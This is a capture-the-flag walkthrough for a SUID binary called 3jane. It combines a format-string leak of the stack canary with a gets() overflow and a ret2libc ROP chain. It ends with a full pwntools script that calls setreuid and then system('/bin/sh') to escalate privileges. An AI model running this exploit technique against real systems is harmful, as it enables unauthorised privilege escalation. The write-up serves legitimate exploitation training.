# Canary Leak(Format String) + Buffer Overflow (ret2libc with Canary enabled)

## Some introduction

Why is the Canary a problem for a ret2libc?

A classic **ret2libc** relies on overwriting the saved return address (saved RIP) on the stack to redirect execution to a libc function (like `system`). To reach the saved RIP, we must write past the local buffer — and in modern binaries, the **stack canary** sits right between the buffer and the saved RBP/RIP.

The canary is a random 8-byte value (on x86-64) placed on the stack at function entry. Before the function returns, the binary checks that the canary is unchanged. If we overwrite it with garbage during our overflow, the program calls `__stack_chk_fail` and aborts — **before** our ROP chain ever runs.

So the canary acts as a **tripwire**:
- We cannot simply overwrite the saved RIP.
- We must **preserve the canary** if we want the function to return normally.

The only way to preserve it is to **know its value** and **write it back exactly** where it belongs.

## The two bugs in `3jane`

Let's get started we only get an executable file with the SUID and some security actived :
```bash 
-rwsr-x---  1 flag06  level06 16808 Jun  9  2026 3jane

level06@rainfall:~$ file ./3jane
./3jane: setuid ELF 64-bit LSB executable, x86-64, dynamically linked, not stripped

level06@rainfall:~$ checksec 3jane
[*] '/home/level06/3jane'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No

```
To understand what this file do we're gonna used **Ghidra** who's a tool for reverse engineering , we use it to :
Disassemble a binary into assembly instructions.
Decompile these instructions into C-like pseudocode.
and we see this :

```c
void log_request(void)
{
    char local_58[72];                 // buffer 72 octets sur la pile
    printf("[3JANE] Request ID: ");
    fflush(stdout);
    fgets(local_58, 0x40, stdin);      // lit 63 chars max
    sVar1 = strcspn(local_58, "\n");
    local_58[sVar1] = '\0';            // enlève le '\n'
    printf("[3JANE] Logging: ");
    printf(local_58);                  // ← FORMAT STRING
    putchar(10);
    access_log_idx++;
}

void authenticate(void)
{
    int iVar1;
    char local_98[136];                // buffer 136 octets
    long local_10;                     // canary

    local_10 = *(long *)(in_FS_OFFSET + 0x28);   // lecture du canary
    printf("[3JANE] Access code: ");
    fflush(stdout);
    gets(local_98);                    // ← BUFFER OVERFLOW
    iVar1 = strncmp(local_98, "STRAYLIGHT_", 0xb);
    if (iVar1 == 0) {
        printf("[3JANE] Access granted. Clearance level: %u\n", vault._4_4_);
    } else {
        puts("[3JANE] Access denied.");
    }
    if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
        __stack_chk_fail();            // ← crash si canary modifié
    }
    return;
}

int main(void)
{
    init_vault();
    print_banner();
    log_request();
    authenticate();
    display_vault();
    return 0;
}
```

This level has **two vulnerabilities** that we  can combine:

1. **Format string** in `log_request()` — lets us **leak** the canary , with :
```c
printf(local_58);      # local_58 = user input
```
2. **Buffer overflow** in `authenticate()` — lets us **overwrite** the saved RIP (once we know the canary), with :
```c
char local_98[136];
gets(local_98);        # no limits
```

## Step 1 — Leak the canary with the format string

We have a format string in **log_request()**. We can use **%p** to leak stack values and find where our marker lands.

```bash
level06@rainfall:~$ echo "AAAABBBB.%p.%p.%p.%p.%p.%p.%p" | ./3jane
  [VILLA STRAYLIGHT] Access restricted.
  [3JANE] Convince me.
[3JANE] Request ID: [3JANE] Logging: AAAABBBB.0x7fffffffe090.(nil).(nil).0x4056ce.(nil).0x4242424241414141.0x252e70252e70252e
...
```
So the buffer starts at argument 6. (0x4242424241414141 = AAAABBBB) To find the canary, 
we probe higher offsets until we see a value ending in 00 (its lowest byte is null by design):

```bash
echo "%15\$p" | ./3jane
level06@rainfall:~$ echo "%15\$p" | ./3jane
  [VILLA STRAYLIGHT] Access restricted.
  [3JANE] Convince me.
[3JANE] Request ID: [3JANE] Logging: 0xd38d09cbd351b700
```
#### What %15$p actually does ?? 
log_request calls printf(local_58) where local_58 is our input.

%15$p tells printf to read the 15th argument (which lives on the stack at [rbp - 8] in authenticate's frame — actually the canary is stored in authenticate, but the format string in log_request can still reach it because both functions share the same stack).

The value is printed in hex: 0xd38d09cbd351b700
Note that value :0xd38d09cbd351b700 is random at every run, So we will have to use %15 read it and use it for the second input 

## Step 2 — Understand the stack layout in authenticate

Before writing the payload, we need to know exactly where the canary, the saved RBP, and the saved RIP are located relative to the buffer.

Disassembly of **authenticate** (can still be done in Ghidra):

```bash
004014e2  PUSH RBP
004014e3  MOV RBP, RSP
004014e6  SUB RSP, 0x90              ; 144 bytes reserved
004014f6  MOV [RBP - 8], RAX         ; store canary
...
0040151f  LEA RAX, [RBP - 0x90]      ; local_98 = rbp - 0x90
00401529  CALL gets                  ; gets(local_98)
...
00401592  LEAVE
00401593  RET
```

Stack Layout

```bash
RBP - 0x90   →  local_98[136]   (0x88 bytes)
RBP - 0x08   →  canary          (8 bytes)
RBP + 0x00   →  saved RBP       (8 bytes)
RBP + 0x08   →  saved RIP       (8 bytes)
```

So the payload must be:
```text
[A * 0x88]      ← fills local_98 up to the canary
[canary]        ← put the leaked canary back in place
[b"a" * 8]      ← saved RBP (junk)
[ROP chain]     ← saved RIP + arguments
```

Offset to reach the canary: 0x90 - 0x08 = 0x88 = 136 bytes.

After that we follow a ret2libc :
**Gadget**
```bash
(gdb) x/3i 0x7ffff7d0f789
0x7ffff7d0f789: pop %rsi
0x7ffff7d0f78b: pop %r15
0x7ffff7d0f78d: ret
```

and at the end with some reflexion with the ROP-Chain we got that :
ROP chain (visual):
```bash
POP_RDI        →  rdi = 1023
1023
POP_RSI_R15    →  rsi = 1023, r15 = 0
1023
0              (r15 padding)
SETREUID       →  setreuid(1023, 1023)
POP_RDI        →  rdi = "/bin/sh"
BINSH
SYSTEM         →  system("/bin/sh")
```

**Final Scrip**

```python
import os
os.environ['TMPDIR'] = '/dev/shm'

from pwn import *

context.clear(arch='amd64', os='linux')
context.log_level = 'error'

# Addresses (libc base = 0x7ffff7c00000, ASLR = 0)
POP_RDI      = 0x7ffff7d0f78b
POP_RSI_R15  = 0x7ffff7d0f789   # pop rsi; pop r15; ret (no 0x0a)
SETREUID     = 0x7ffff7d270d0
BINSH        = 0x7ffff7dcb42f
SYSTEM       = 0x7ffff7c58750
FLAG06_UID   = 1023

# ROP chain
rop  = p64(POP_RDI)     + p64(FLAG06_UID)
rop += p64(POP_RSI_R15) + p64(FLAG06_UID) + p64(0)
rop += p64(SETREUID)
rop += p64(POP_RDI)     + p64(BINSH)
rop += p64(SYSTEM)

io = process('/home/level06/3jane')

# Step 1: leak canary
io.sendline(b'%15$p')
io.recvline()   # banner line 1
io.recvline()   # banner line 2
line = io.recvline()

canary = int(line.split()[-1], 16).to_bytes(8, 'little')
print(f"[+] Canary: {hex(int.from_bytes(canary, 'little'))}")

# Step 2: overflow (same process)
payload = b'A' * 0x88 + canary + b'a' * 8 + rop
io.sendline(payload)
io.interactive()
```